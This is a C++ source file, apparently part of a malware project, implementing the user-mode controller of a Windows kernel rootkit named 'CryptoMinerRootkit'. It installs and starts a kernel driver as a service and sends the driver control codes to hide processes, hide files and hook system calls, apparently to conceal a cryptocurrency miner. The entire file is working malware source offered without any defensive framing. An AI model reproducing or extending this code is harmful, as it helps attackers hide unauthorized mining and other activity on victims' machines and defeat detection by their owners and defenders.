#include "kernel_rootkit.h"
#include <iostream>
#include <windows.h>
#include <winioctl.h>
#include <string>

#define DEVICE_NAME "\\\\.\\CryptoMinerRootkit"
#define IOCTL_HIDE_PROCESSES CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_FILES CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HOOK_SYSCALLS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

void KernelRootkit::initialize() {
    std::cout << "Initializing kernel rootkit..." << std::endl;
    
    // Load the kernel driver
    loadDriver();
    
    // Initialize system call hooks
    hookSystemCalls();
    
    std::cout << "Kernel rootkit initialized successfully" << std::endl;
}

void KernelRootkit::hideProcesses() {
    std::cout << "Hiding processes using kernel rootkit..." << std::endl;
    
    HANDLE hDevice = CreateFileA(DEVICE_NAME, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) {
        std::cerr << "Failed to open device: " << GetLastError() << std::endl;
        return;
    }
    
    DWORD bytesReturned;
    if (!DeviceIoControl(hDevice, IOCTL_HIDE_PROCESSES, NULL, 0, NULL, 0, &bytesReturned, NULL)) {
        std::cerr << "Failed to hide processes: " << GetLastError() << std::endl;
    }
    
    CloseHandle(hDevice);
    std::cout << "Processes hidden successfully" << std::endl;
}

void KernelRootkit::hideFiles() {
    std::cout << "Hiding files using kernel rootkit..." << std::endl;
    
    HANDLE hDevice = CreateFileA(DEVICE_NAME, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) {
        std::cerr << "Failed to open device: " << GetLastError() << std::endl;
        return;
    }
    
    DWORD bytesReturned;
    if (!DeviceIoControl(hDevice, IOCTL_HIDE_FILES, NULL, 0, NULL, 0, &bytesReturned, NULL)) {
        std::cerr << "Failed to hide files: " << GetLastError() << std::endl;
    }
    
    CloseHandle(hDevice);
    std::cout << "Files hidden successfully" << std::endl;
}

void KernelRootkit::hookSystemCalls() {
    std::cout << "Hooking system calls..." << std::endl;
    
    HANDLE hDevice = CreateFileA(DEVICE_NAME, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) {
        std::cerr << "Failed to open device: " << GetLastError() << std::endl;
        return;
    }
    
    DWORD bytesReturned;
    if (!DeviceIoControl(hDevice, IOCTL_HOOK_SYSCALLS, NULL, 0, NULL, 0, &bytesReturned, NULL)) {
        std::cerr << "Failed to hook system calls: " << GetLastError() << std::endl;
    }
    
    CloseHandle(hDevice);
    std::cout << "System calls hooked successfully" << std::endl;
}

void KernelRootkit::loadDriver() {
    std::cout << "Loading kernel driver..." << std::endl;
    
    // Create a service for the driver
    SC_HANDLE hSCManager = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!hSCManager) {
        std::cerr << "Failed to open SC Manager: " << GetLastError() << std::endl;
        return;
    }
    
    SC_HANDLE hService = CreateServiceA(
        hSCManager,
        "CryptoMinerRootkit",
        "CryptoMiner Rootkit",
        SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL,
        "System32\\drivers\\CryptoMinerRootkit.sys",
        NULL, NULL, NULL, NULL, NULL
    );
    
    if (!hService) {
        if (GetLastError() != ERROR_SERVICE_EXISTS) {
            std::cerr << "Failed to create service: " << GetLastError() << std::endl;
            CloseServiceHandle(hSCManager);
            return;
        }
        
        hService = OpenServiceA(hSCManager, "CryptoMinerRootkit", SERVICE_ALL_ACCESS);
        if (!hService) {
            std::cerr << "Failed to open service: " << GetLastError() << std::endl;
            CloseServiceHandle(hSCManager);
            return;
        }
    }
    
    // Start the service
    if (!StartServiceA(hService, 0, NULL)) {
        if (GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
            std::cerr << "Failed to start service: " << GetLastError() << std::endl;
            CloseServiceHandle(hService);
            CloseServiceHandle(hSCManager);
            return;
        }
    }
    
    CloseServiceHandle(hService);
    CloseServiceHandle(hSCManager);
    std::cout << "Kernel driver loaded successfully" << std::endl;
}